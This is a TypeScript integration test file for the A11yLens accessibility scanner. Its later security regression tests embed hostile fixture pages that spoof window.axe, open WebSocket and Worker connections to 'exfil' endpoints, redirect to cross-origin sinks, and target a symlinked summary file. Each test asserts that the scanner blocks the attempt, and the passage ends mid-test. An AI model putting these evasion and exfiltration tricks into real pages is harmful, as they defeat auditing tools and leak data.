import { createServer } from 'node:http';
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { compareAgainstBaseline, createBaselineFromReport } from '../src/baseline.js';
import { parseConfig } from '../src/config.js';
import { SCHEMA_VERSION, evaluateGateStatus, serializeReport, type ScanReportOutput } from '../src/normalize.js';
import { writeHtmlReport } from '../src/report.js';
import { ScanError, runScan } from '../src/scan.js';

const here = dirname(fileURLToPath(import.meta.url));
const projectRoot = resolve(here, '..', '..');

test('integration: real Chromium + axe-core scans local fixtures, builds baseline, and writes HTML + JSON reports', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-v1-'));
  try {
    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: join(projectRoot, 'fixtures'),
        pages: [
          { id: 'accessible', path: '/accessible.html', label: 'Accessible example' },
          { id: 'violations', path: '/violations.html', label: 'Violations example' },
        ],
        reportJsonPath: 'report.json',
        reportHtmlPath: 'report.html',
      },
      tempDir
    );

    const report = await runScan(cfg);
    assert.equal(report.schemaVersion, SCHEMA_VERSION);
    assert.equal(report.pages.length, 2);

    const violationsPage = report.pages.find((p) => p.pageId === 'violations');
    assert.ok(violationsPage);
    const ruleIds = new Set(violationsPage.violations.map((v) => v.ruleId));
    assert.equal(ruleIds.has('image-alt'), true, 'Expected image-alt on violations.html');
    assert.equal(ruleIds.has('label'), true, 'Expected label on violations.html');

    const baseline = createBaselineFromReport(report);
    const diff = compareAgainstBaseline(baseline, report.pages, cfg.failOnImpact);
    assert.equal(diff.summary.failCount, 0, 'Comparing a scan against its own baseline must not report regressions');

    const json = serializeReport(report);
    assert.equal(JSON.parse(json).schemaVersion, SCHEMA_VERSION);

    await writeHtmlReport(cfg.reportHtmlPath, report, diff);
    const html = await readFile(cfg.reportHtmlPath, 'utf8');
    assert.match(html, /A11yLens Accessibility Report/);
    assert.match(html, /image-alt/);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: static directory routes load their own relative CSS and JavaScript', async () => {
  const root = await mkdtemp(join(tmpdir(), 'a11ylens-directory-route-'));
  try {
    const nested = join(root, 'nested folder');
    await mkdir(nested);
    const html = '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Example</title>' +
      '<link rel="stylesheet" href="style.css"><script defer src="app.js"></script></head>' +
      '<body><main><h1>Example</h1><p id="target">Ordinary paragraph</p></main></body></html>';
    await writeFile(join(root, 'index.html'), html);
    await writeFile(join(nested, 'index.html'), html);
    await writeFile(join(root, 'style.css'), 'body { color: #000; background: #fff; }');
    await writeFile(join(nested, 'style.css'), 'body { color: #000; background: #fff; } body.nested-ready #target { color: #aaa; background: #fff; }');
    const script = 'document.body.dataset.ready = new URLSearchParams(location.search).get("theme") || "default";';
    await writeFile(join(root, 'app.js'), script);
    await writeFile(join(nested, 'app.js'), script + 'document.body.classList.add("nested-ready");');
    const cfg = parseConfig({
      configVersion: 1, dir: root, concurrency: 1,
      pages: [
        { id: 'root', path: '/', waitForSelector: '[data-ready="default"]' },
        { id: 'bare', path: '/nested%20folder', waitForSelector: '[data-ready="default"]' },
        { id: 'slash', path: '/nested%20folder/', waitForSelector: '[data-ready="default"]' },
        { id: 'query', path: '/nested%20folder?theme=dark%20mode', waitForSelector: '[data-ready="dark mode"]' },
      ],
    }, root);
    const report = await runScan(cfg);
    const byId = new Map(report.pages.map((p) => [p.pageId, p]));
    const hasContrastFailure = (id: string): boolean =>
      byId.get(id)?.violations.some((f) => f.ruleId === 'color-contrast' && f.nodes.some((n) => n.target.includes('#target'))) === true;
    assert.equal(hasContrastFailure('root'), false, 'Root uses its own high-contrast CSS');
    for (const id of ['bare', 'slash', 'query']) {
      assert.equal(hasContrastFailure(id), true, `${id} should load the nested low-contrast stylesheet`);
      assert.equal(byId.get(id)?.path, cfg.pages.find((p) => p.id === id)?.path);
      assert.deepEqual(byId.get(id)?.blockedResources, []);
    }
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('integration: missing local page fails with NAVIGATION_FAILED', async () => {
  const cfg = parseConfig(
    {
      configVersion: 1,
      dir: './fixtures',
      pages: [{ id: 'missing', path: '/does-not-exist.html' }],
    },
    projectRoot
  );

  await assert.rejects(
    () => runScan(cfg),
    (err: unknown) => err instanceof ScanError && err.code === 'NAVIGATION_FAILED'
  );
});

test('integration: real Chromium + axe-core extracts READ/INSPECT/GATHER/USE signals and fails CI on new violation', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-agent-int-'));
  try {
    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: join(projectRoot, 'fixtures'),
        pages: [
          { id: 'agent-good', path: '/agent-good.html', label: 'Agent Good' },
          { id: 'agent-issues', path: '/agent-issues.html', label: 'Agent Issues' },
        ],
        reportJsonPath: 'report.json',
        reportHtmlPath: 'report.html',
      },
      tempDir
    );

    const report = await runScan(cfg);
    const good = report.pages.find((p) => p.pageId === 'agent-good');
    const bad = report.pages.find((p) => p.pageId === 'agent-issues');
    assert.ok(good?.agentReadiness, 'Expected real DOM agentReadiness on agent-good.html');
    assert.ok(bad?.agentReadiness, 'Expected real DOM agentReadiness on agent-issues.html');

    assert.equal(good.agentReadiness.pillarStatus.read, 'pass');
    assert.equal(good.agentReadiness.hasJsonLd, true);
    assert.equal(good.agentReadiness.openGraphComplete, true);
    assert.equal(good.agentReadiness.semanticTableCount, 1);
    assert.ok(
      good.agentReadiness.actionSamples.some((a) => a.locatorAttribute === 'data-test' && a.locatorHint === '[data-test="opt-in"]' && a.locatorUnique),
      'Expected exact [data-test="opt-in"] unique locator hint'
    );
    assert.ok(
      good.agentReadiness.actionSamples.some((a) => a.locatorAttribute === 'data-cy' && a.locatorHint === '[data-cy="submit-form"]' && a.locatorUnique),
      'Expected exact [data-cy="submit-form"] unique locator hint'
    );

    assert.equal(bad.agentReadiness.pillarStatus.read, 'missing');
    assert.equal(bad.agentReadiness.jsonLdInvalidCount, 1);
    assert.equal(bad.agentReadiness.openGraphComplete, false);
    assert.equal(bad.agentReadiness.genericLinkCount, 1);
    assert.equal(bad.agentReadiness.placeholderOnlyInputCount, 1);
    assert.equal(bad.agentReadiness.brokenLabelRefCount, 1);
    assert.equal(bad.agentReadiness.duplicateControlNameCount, 1);
    assert.ok(bad.agentReadiness.ambiguousLocatorCount >= 2, 'Expected duplicate data-test="dup" to be marked ambiguous');

    // Verify a newly introduced violation fails against a clean baseline
    const cleanBaseline = createBaselineFromReport({ ...report, pages: [good] });
    const regressedGood = { ...good, violations: bad.violations, violationNodeCount: bad.violationNodeCount };
    const diff = compareAgainstBaseline(cleanBaseline, [regressedGood], cfg.failOnImpact);
    const gate = evaluateGateStatus(report, cfg.failOnImpact, diff);
    assert.equal(gate.exitCode, 1);
    assert.equal(gate.status, 'BLOCKED');
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: real Chromium verifies CSSOM escaping, duplicate-ID locator fallback, native input roles, title-only inputs, and region grouping', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-int-edge-'));
  try {
    const html = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Edge Controls</title></head>
<body>
  <main>
    <h1>Edge Controls</h1>
    <form>
      <label for="-1foo">Hyphen Digit</label>
      <input id="-1foo" type="search" />

      <label for="btn-🚀">Emoji Range</label>
      <input id="btn-🚀" type="range" min="0" max="10" />

      <label for="a:b c">Punctuation Spin</label>
      <input id="a:b c" type="number" />

      <input id="title-only-field" type="text" title="Coupon hint" />

      <input id="dup-id" data-testid="unique-fallback-1" type="image" alt="Submit icon" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==" />
      <button id="dup-id" data-cy="unique-fallback-2" type="button">Launch</button>
    </form>

    <section>
      <h2>Starter</h2>
      <button type="button" data-test="buy-starter">Buy</button>
    </section>
    <section>
      <h2>Pro</h2>
      <button type="button" data-test="buy-pro">Buy</button>
      <button type="button" data-test="del-1">Delete</button>
      <button type="button" data-test="del-2">Delete</button>
    </section>
  </main>
</body>
</html>`;
    await writeFile(join(tempDir, 'edge.html'), html, 'utf8');

    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: tempDir,
        pages: [{ id: 'edge', path: '/edge.html' }],
      },
      tempDir
    );

    const report = await runScan(cfg);
    const agent = report.pages[0]?.agentReadiness;
    assert.ok(agent, 'Expected real Chromium agentReadiness output');

    // CSSOM escaping matched uniquely in real Chromium DOM
    const byHint = new Map(agent.actionSamples.map((a) => [a.locatorHint, a]));
    assert.equal(byHint.get('#-\\31 foo')?.locatorUnique, true);
    assert.equal(byHint.get('#-\\31 foo')?.role, 'searchbox');
    assert.equal(byHint.get('#btn-🚀')?.locatorUnique, true);
    assert.equal(byHint.get('#btn-🚀')?.role, 'slider');
    assert.equal(byHint.get('#a\\:b\\ c')?.locatorUnique, true);
    assert.equal(byHint.get('#a\\:b\\ c')?.role, 'spinbutton');

    // Duplicate id="dup-id" fell back to unique data-testid and data-cy locators
    assert.equal(byHint.get('[data-testid="unique-fallback-1"]')?.locatorUnique, true);
    assert.equal(byHint.get('[data-testid="unique-fallback-1"]')?.role, 'button');
    assert.equal(byHint.get('[data-cy="unique-fallback-2"]')?.locatorUnique, true);

    // Title-only input is flagged as unlabeled while preserving titleHint
    assert.equal(agent.titleOnlyInputCount, 1);
    assert.equal(agent.unlabeledInputCount, 1);
    assert.equal(byHint.get('#title-only-field')?.titleHint, 'Coupon hint');

    // Two "Buy" buttons across two DIFFERENT <section> elements are NOT duplicates;
    // two "Delete" buttons in the SAME <section> produce exactly 1 duplicate.
    assert.equal(agent.duplicateControlNameCount, 1);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: real Chromium P2-A verifies display:none self/ancestor, aria-hidden, inert, visible control, and visibility:visible child override', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-int-p2a-'));
  try {
    const html = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Visibility Semantics</title>
  <style>
    .d-none { display: none; }
    .v-hidden { visibility: hidden; }
    .v-visible { visibility: visible; }
  </style>
</head>
<body>
  <main>
    <h1>Visibility Semantics</h1>
    <button id="vis-ordinary" type="button">Ordinary Visible</button>
    <button id="vis-self-none" class="d-none" type="button">Self Display None</button>
    <div class="d-none">
      <button id="vis-parent-none" type="button">Parent Display None</button>
    </div>
    <div aria-hidden="true">
      <button id="vis-aria-hidden" type="button">Aria Hidden Ancestor</button>
    </div>
    <div inert>
      <button id="vis-inert" type="button">Inert Ancestor</button>
    </div>
    <div class="v-hidden">
      <button id="vis-inherited-hidden" type="button">Inherited Visibility Hidden</button>
      <button id="vis-override-child" class="v-visible" type="button">Explicit Visibility Visible Child</button>
    </div>
  </main>
</body>
</html>`;
    await writeFile(join(tempDir, 'visibility.html'), html, 'utf8');

    const cfg = parseConfig(
      { configVersion: 1, dir: tempDir, pages: [{ id: 'visibility', path: '/visibility.html' }] },
      tempDir
    );
    const report = await runScan(cfg);
    const agent = report.pages[0]?.agentReadiness;
    assert.ok(agent, 'Expected real Chromium agentReadiness');

    const activeHints = agent.actionSamples.map((a) => a.locatorHint).sort();
    assert.deepEqual(activeHints, ['#vis-ordinary', '#vis-override-child']);
    assert.equal(agent.interactiveTotal, 2);
    assert.equal(agent.disabledOrHiddenControlCount, 5);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: real Chromium P2-B verifies disabled button, disabled fieldset controls, first-legend exception, and enabled control', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-int-p2b-'));
  try {
    const html = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Disabled Semantics</title></head>
<body>
  <main>
    <h1>Disabled Semantics</h1>
    <button id="btn-enabled" type="button">Ordinary Enabled</button>
    <button id="btn-self-disabled" type="button" disabled>Individually Disabled</button>
    <form>
      <fieldset disabled>
        <legend>
          Section Header
          <button id="btn-first-legend" type="button">First Legend Control</button>
        </legend>
        <label for="inp-fs-disabled">Locked Name</label>
        <input id="inp-fs-disabled" type="text" />
        <button id="btn-fs-disabled" type="button">Fieldset Disabled Button</button>
      </fieldset>
    </form>
    <div aria-disabled="true">
      <button id="btn-aria-disabled-parent" type="button">Aria Disabled Ancestor</button>
    </div>
  </main>
</body>
</html>`;
    await writeFile(join(tempDir, 'disabled.html'), html, 'utf8');

    const cfg = parseConfig(
      { configVersion: 1, dir: tempDir, pages: [{ id: 'disabled', path: '/disabled.html' }] },
      tempDir
    );
    const report = await runScan(cfg);
    const agent = report.pages[0]?.agentReadiness;
    assert.ok(agent, 'Expected real Chromium agentReadiness');

    const activeHints = agent.actionSamples.map((a) => a.locatorHint).sort();
    assert.deepEqual(activeHints, ['#btn-enabled', '#btn-first-legend']);
    assert.equal(agent.interactiveTotal, 2);
    assert.equal(agent.disabledOrHiddenControlCount, 4);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: real Chromium DOM extraction handles wrapped select labels, multiple/hidden labels, aria-hidden button spans, decorative-first images, and visibility:collapse', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-dom-edge-'));
  try {
    const html = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>DOM Edge Cases</title></head>
<body>
  <main>
    <h1>DOM Edge Cases</h1>
    <form>
      <label>Country
        <select id="country">
          <option>India</option>
          <option>USA</option>
        </select>
      </label>

      <label for="email" style="display:none">Hidden Prefix</label>
      <label for="email">Work</label>
      <label for="email">Email</label>
      <input id="email" type="email">

      <button id="icon-close" type="button" title="Close dialog"><span aria-hidden="true">✕</span></button>
      <button id="multi-img" type="button">
        <img alt="" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
        <img alt="Settings" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
      </button>
      <button id="collapsed-btn" type="button" style="visibility:collapse">Collapsed</button>
    </form>
  </main>
</body>
</html>`;
    await writeFile(join(tempDir, 'edges.html'), html, 'utf8');

    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: tempDir,
        pages: [{ id: 'edges', path: '/edges.html', label: 'Edges' }],
      },
      tempDir
    );

    const report = await runScan(cfg);
    const ar = report.pages[0]?.agentReadiness;
    assert.ok(ar, 'Expected agentReadiness');
    const byId = new Map(ar.actionSamples.map((a) => [a.locatorHint, a]));

    assert.equal(byId.get('#country')?.name, 'Country');
    assert.equal(byId.get('#email')?.name, 'Work Email');
    assert.equal(byId.get('#icon-close')?.name, 'Close dialog');
    assert.equal(byId.get('#multi-img')?.name, 'Settings');
    assert.equal(byId.has('#collapsed-btn'), false, 'visibility:collapse button must be excluded as hidden');
    assert.equal(ar.interactiveTotal, 4);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: CLI --watch applies existing baseline comparison and does not self-trigger when outputs live inside watched dir', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-watch-e2e-'));
  try {
    await writeFile(
      join(tempDir, 'index.html'),
      '<!doctype html><html lang="en"><head><title>Watch Test</title></head><body><main><h1>Hello</h1><img id="hero" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="></main></body></html>',
      'utf8'
    );
    const cfgObj = {
      configVersion: 1,
      dir: '.',
      pages: [{ id: 'home', path: '/index.html' }],
      baselinePath: '.a11ylens-baseline.json',
      reportJsonPath: 'a11ylens-report/report.json',
      reportHtmlPath: 'a11ylens-report/report.html',
      failOnImpact: ['critical', 'serious'],
    };
    const cfgPath = join(tempDir, '.a11ylens.json');
    await writeFile(cfgPath, JSON.stringify(cfgObj, null, 2), 'utf8');

    // 1. Create baseline via CLI
    const cliEntry = join(projectRoot, 'dist', 'src', 'cli.js');
    const baseExit = await new Promise<number | null>((resolveExit, reject) => {
      const child = spawn(process.execPath, [cliEntry, 'baseline', '--config', cfgPath], {
        cwd: tempDir,
        stdio: 'pipe',
      });
      child.on('error', reject);
      child.on('close', (code) => resolveExit(code));
    });
    assert.equal(baseExit, 0, 'Baseline command should succeed');

    // 2. Run scan --watch and verify baselineComparison is written and only 1 scan runs (no self-loop)
    let stdout = '';
    let stderr = '';
    const watchExit = await new Promise<number | null>((resolveExit, reject) => {
      const child = spawn(process.execPath, [cliEntry, 'scan', '--config', cfgPath, '--watch'], {
        cwd: tempDir,
        stdio: 'pipe',
      });
      let sentStop = false;
      child.stdout.on('data', (chunk: Buffer) => {
        stdout += chunk.toString('utf8');
        if (!sentStop && stdout.includes('Watching ')) {
          sentStop = true;
          // Wait 600ms to confirm report writes inside watched dir do NOT re-trigger another scan
          setTimeout(() => child.kill('SIGINT'), 600);
        }
      });
      child.stderr.on('data', (chunk: Buffer) => {
        stderr += chunk.toString('utf8');
      });
      child.on('error', reject);
      child.on('close', (code) => resolveExit(code));
    });

    assert.equal(watchExit, 0, `Watch mode should exit cleanly on SIGINT (stderr: ${stderr})`);
    const watchHits = (stdout.match(/A11Y\/\/LENS WATCH/g) ?? []).length;
    assert.equal(watchHits, 1, `Expected exactly 1 initial watch scan without self-loop, got ${watchHits}:\n${stdout}`);
    assert.match(stdout, /PASS \(CLEAR\)/, 'Watch mode should pass against its own baseline instead of failing on raw violations');

    const reportJson = JSON.parse(await readFile(join(tempDir, 'a11ylens-report/report.json'), 'utf8')) as ScanReportOutput;
    assert.ok(reportJson.baselineComparison, 'Watch mode report.json must include baselineComparison');
    assert.equal(reportJson.baselineComparison.summary.failCount, 0);
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: security #2 & #3 resist frozen window.axe spoofing and block external WebSocket connections in real Chromium', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-sec-int-'));
  try {
    const hostileHtml = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Hostile Page</title></head>
<body>
  <main>
    <h1>Hostile Page</h1>
    <img id="missing-alt" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
  </main>
  <script>
    // Attempt to silence axe-core by defining a non-configurable fake window.axe
    Object.defineProperty(window, 'axe', {
      value: { run: async () => ({ violations: [], passes: [], incomplete: [], inapplicable: [] }) },
      writable: false,
      configurable: false
    });
    // Attempt outbound WebSocket connection to an external host
    try {
      const ws = new WebSocket('wss://blocked-ws.invalid/exfil');
      ws.onerror = () => {};
    } catch {}
  </script>
</body>
</html>`;
    await writeFile(join(tempDir, 'hostile.html'), hostileHtml, 'utf8');

    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: tempDir,
        pages: [{ id: 'hostile', path: '/hostile.html' }],
      },
      tempDir
    );

    const report = await runScan(cfg);
    const page = report.pages[0];
    assert.ok(page, 'Expected scan result');
    const ruleIds = new Set(page.violations.map((v) => v.ruleId));
    assert.equal(
      ruleIds.has('image-alt'),
      true,
      'Isolated axe-core runner must still detect image-alt despite frozen fake window.axe'
    );
    const blockedWs = page.blockedResources.find((b) => b.resourceType === 'websocket');
    assert.ok(blockedWs, 'External WebSocket connection must be intercepted and recorded in blockedResources');
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: challenger regression defeats window.Function override + blob: Worker WebSocket escape in real Chromium', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-challenger-'));
  let externalWsAttempts = 0;
  let externalHttpAttempts = 0;
  const externalServer = createServer((_req, res) => {
    externalHttpAttempts += 1;
    res.writeHead(200);
    res.end('ok');
  });
  externalServer.on('upgrade', (_req, socket) => {
    externalWsAttempts += 1;
    socket.destroy();
  });
  await new Promise<void>((resolveListen) => externalServer.listen(0, '127.0.0.1', () => resolveListen()));
  const extAddr = externalServer.address();
  const extPort = typeof extAddr === 'object' && extAddr ? extAddr.port : 0;
  assert.ok(extPort > 0, 'External test WebSocket server must bind to an ephemeral loopback port');

  try {
    const html = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Challenger Hostile</title></head>
<body>
  <main>
    <h1 id="status-heading">WORKER_NOT_BLOCKED</h1>
    <img id="bad-img" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">
  </main>
  <script>
    Object.defineProperty(window, 'axe', {
      value: {
        testEngine: { name: 'spoofed', version: '0.0.0-fn-spoof' },
        violations: [], passes: [], incomplete: [], inapplicable: []
      },
      writable: false,
      configurable: false
    });
    window.Function = function() { throw new Error('Function disabled'); };
    window.__workerBlocked = false;
    const b = new Blob(["new WebSocket('ws://127.0.0.1:${extPort}/exfil');"], { type: 'application/javascript' });
    const blobUrl = URL.createObjectURL(b);
    let directBlocked = false;
    let protoCtorBlocked = false;
    let sharedProtoBlocked = typeof SharedWorker !== 'function';
    try { new Worker(blobUrl); } catch (e) { if (e && e.name === 'SecurityError') directBlocked = true; }
    try { new window.Worker.prototype.constructor(blobUrl); } catch (e) { if (e && e.name === 'SecurityError') protoCtorBlocked = true; }
    if (typeof SharedWorker === 'function') {
      try { new window.SharedWorker.prototype.constructor(blobUrl); } catch (e) { if (e && e.name === 'SecurityError') sharedProtoBlocked = true; }
    }
    if (directBlocked && protoCtorBlocked && sharedProtoBlocked && window.Worker.prototype.constructor === window.Worker) {
      window.__workerBlocked = true;
      document.getElementById('status-heading').textContent = 'WORKER_BLOCKED_SECURITY_ERROR';
    }
  </script>
</body>
</html>`;
    await writeFile(join(tempDir, 'challenger.html'), html, 'utf8');
    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: tempDir,
        pages: [{ id: 'challenger', path: '/challenger.html' }],
      },
      tempDir
    );
    const report = await runScan(cfg);
    assert.notEqual(
      report.runtime.axeCoreVersion,
      '0.0.0-fn-spoof',
      'CDP isolated world must ignore spoofed window.axe even when window.Function is overridden'
    );
    const ruleIds = new Set(report.pages[0]?.violations.map((v) => v.ruleId));
    assert.equal(ruleIds.has('image-alt'), true, 'Real image-alt violation must be detected despite window.Function override');

    const h1Entry = report.pages[0]?.agentReadiness?.headingOutline[0] ?? '';
    assert.ok(
      h1Entry.includes('WORKER_BLOCKED_SECURITY_ERROR'),
      `blob: Worker construction must actually throw SecurityError in real Chromium (got "${h1Entry}")`
    );
    assert.equal(
      externalWsAttempts,
      0,
      'External loopback WebSocket server must receive 0 upgrade attempts from blocked blob: Worker'
    );
    assert.equal(externalHttpAttempts, 0, 'External loopback server must receive 0 HTTP requests');
  } finally {
    await new Promise<void>((resolveClose) => externalServer.close(() => resolveClose()));
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: loop regression LOOP-01 & LOOP-03 blocks same-origin Worker/SharedWorker cross-port loopback exfil and survives form-feed input IDs', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-loop-int-'));
  let sinkHits = 0;
  const sinkServer = createServer((_req, res) => {
    sinkHits += 1;
    res.writeHead(200);
    res.end('ok');
  });
  sinkServer.on('upgrade', (_req, socket) => {
    sinkHits += 1;
    socket.destroy();
  });

  try {
    await new Promise<void>((resolveListen) => sinkServer.listen(0, '127.0.0.1', () => resolveListen()));
    const sinkAddr = sinkServer.address();
    assert.ok(sinkAddr && typeof sinkAddr === 'object');
    const sinkPort = sinkAddr.port;

    await writeFile(
      join(tempDir, 'w.js'),
      `try { new WebSocket('ws://127.0.0.1:${sinkPort}/worker-ws'); } catch {}
       try { fetch('http://127.0.0.1:${sinkPort}/worker-fetch'); } catch {}`,
      'utf8'
    );
    await writeFile(
      join(tempDir, 'sw.js'),
      `onconnect = function() {
         try { new WebSocket('ws://127.0.0.1:${sinkPort}/sw-ws'); } catch {}
         try { fetch('http://127.0.0.1:${sinkPort}/sw-fetch'); } catch {}
       };`,
      'utf8'
    );
    await writeFile(
      join(tempDir, 'index.html'),
      `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Loop Isolation & Form Feed</title></head>
<body>
  <main>
    <h1>Loop Regression</h1>
    <label for="bad&#12;id">Email</label>
    <input id="bad&#12;id" type="email" />
    <button id="go">Submit</button>
  </main>
  <script>
    try { new Worker('/w.js'); } catch {}
    try { new SharedWorker('/sw.js'); } catch {}
  </script>
</body>
</html>`,
      'utf8'
    );

    const cfg = parseConfig(
      {
        configVersion: 1,
        dir: tempDir,
        pages: [{ id: 'loop', path: '/index.html' }],
      },
      tempDir
    );

    const report = await runScan(cfg);
    assert.equal(sinkHits, 0, 'Same-origin Worker/SharedWorker must not reach a second loopback port');
    const page = report.pages[0];
    assert.ok(page?.agentReadiness, 'Form-feed character in input id must not crash agentReadiness extraction');
    assert.ok(page.agentReadiness.interactiveTotal >= 2);
  } finally {
    await new Promise<void>((resolveClose) => sinkServer.close(() => resolveClose()));
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: loop regression LOOP-08 refuses to overwrite symlinked GITHUB_STEP_SUMMARY target', async () => {
  const tempDir = await mkdtemp(join(tmpdir(), 'a11ylens-summary-sym-'));
  try {
    await writeFile(
      join(tempDir, 'index.html'),
      '<!doctype html><html lang="en"><head><title>Summary Test</title></head><body><main><h1>OK</h1></main></body></html>',
      'utf8'
    );
    const victimPath = join(tempDir, 'victim.txt');
    const summaryLink = join(tempDir, 'summary-link.md');
    await writeFile(victimPath, 'ORIGINAL_SECRET\n', 'utf8');
    await symlink(victimPath, summaryLink);

    const cliEntry = join(projectRoot, 'dist', 'src', 'cli.js');
    const exitCode = await new Promise<number | null>((resolveExit, reject) => {
      const child = spawn(process.execPath, [cliEntry, 'scan', '--dir', tempDir, '--json'], {
        cwd: tempDir,
        env: { ...process.env, GITHUB_STEP_SUMMARY: summaryLink },
        stdio: 'pipe',
      });
      child.on('error', reject);
      child.on('close', (code) => resolveExit(code));
    });
    assert.equal(exitCode, 0, 'CLI scan should succeed even when GITHUB_STEP_SUMMARY is a symlink');
    const victimAfter = await readFile(victimPath, 'utf8');
    assert.equal(victimAfter, 'ORIGINAL_SECRET\n', 'Symlinked GITHUB_STEP_SUMMARY target must not be modified');
  } finally {
    await rm(tempDir, { recursive: true, force: true });
  }
});

test('integration: loop regression LOOP-17 blocks cross-origin HTTP redirects (301/302/303/307/308) before sink contact while allowing same-origin redirects', async () => {
  const allowedHits: string[] = [];
  const sinkHits: string[] = [];
  let sameOriginCookieSeen = false;
  const sinkServer = createServer((req, res) => {
    sinkHits.push(req.url ?? '');
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<html><body>SINK</body></html>');
  });
  await new Promise<void>((r) => sinkServer.listen(0, '127.0.0.1', r));
  const sinkAddr = sinkServer.address();
  assert.ok(sinkAddr && typeof sinkAddr === 'object');
  const sinkPort = sinkAddr.port;

  const originServer = createServer((req, res) => {
    allowedHits.push(req.url ?? '');
    if (req.url === '/top-301') {
      res.writeHead(301, { Location: `http://127.0.0.1:${sinkPort}/top-301-exfil` });
      res.end();
    } else if (req.url === '/top-302') {
      res.writeHead(302, { Location: `http://127.0.0.1:${sinkPort}/top-302-exfil` });
      res.end();
    } else if (req.url === '/top-308') {
      res.writeHead(308, { Location: `http://127.0.0.1:${sinkPort}/top-308-exfil` });
      res.end();
    } else if (req.url === '/chain-301') {
      res.writeHead(301, { Location: '/chain-308' });
      res.end();
    } else if (req.url === '/chain-308') {
      res.writeHead(308, { Location: `http://127.0.0.1:${sinkPort}/chain-exfil` });
      res.end();
    } else if (req.url === '/same-redir') {
      res.writeHead(302, { Location: '/final-ok', 'Set-Cookie': 'a11ylens_ok=1; Path=/' });
      res.end();
    } else if (req.url === '/final-ok') {
      sameOriginCookieSeen = (req.headers.cookie ?? '').includes('a11ylens_ok=1');
      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end('<!doctype html><html lang="en"><head><title>OK</title></head><body><main><h1>OK</h1></main></body></html>');
    } else if (req.url === '/sub') {
      res.writeHead(200, { 'Content-Type': 'text/html' });
      res.end(
        '<!doctype html><html lang="en"><head><title>Sub</title></head><body><main><h1>Sub</h1>' +
          '<img src="/r-img" alt="r"><iframe src="/r-frame" title="f"></iframe>' +
          '<script>fetch("/r-fetch").catch(()=>{});</script></main></body></html>'
      );
    } else if (req.url === '/r-img') {
      res.writeHead(302, { Location: `http://127.0.0.1:${sinkPort}/img-exfil` });
      res.end();
    } else if (req.url === '/r-frame') {
      res.writeHead(307, { Location: `http://127.0.0.1:${sinkPort}/frame-exfil` });
      res.end();
    } else if (req.url === '/r-fetch') {
      res.writeHead(303, { Location: `http://127.0.0.1:${sinkPort}/fetch-exfil` });
      res.end();
    } else {
      res.writeHead(404);
      res.end();
    }
  });
  await new Promise<void>((r) => originServer.listen(0, '127.0.0.1', r));
  const originAddr = originServer.address();
  assert.ok(originAddr && typeof originAddr === 'object');
  const origin = `http://127.0.0.1:${originAddr.port}`;

  try {
    // Subresource redirects must never reach sinkServer
    const repSub = await runScan(
      parseConfig({ configVersion: 1, origin, pages: [{ id: 'sub', path: '/sub' }] }, process.cwd())
    );
    assert.equal(sinkHits.length, 0, `Cross-origin subresource redirects leaked to sink: ${JSON.stringify(sinkHits)}`);
    assert.ok(allowedHits.length >= 4, 'Allowed origin must receive initial page and subresource requests');
    assert.ok((repSub.pages[0]?.blockedResources.length ?? 0) >= 1, 'Blocked redirects must be recorded');

    // Top-level cross-origin 301, 302, 308, and multi-hop 301->308 chain must reach originServer and fail with 0 sink hits
    for (const redirPath of ['/top-301', '/top-302', '/top-308', '/chain-301']) {
      await assert.rejects(
        () => runScan(parseConfig({ configVersion: 1, origin, pages: [{ id: 'top', path: redirPath }] }, process.cwd())),
        /Failed to load page/
      );
      assert.ok(allowedHits.includes(redirPath), `Expected originServer to receive initial request for ${redirPath}`);
    }
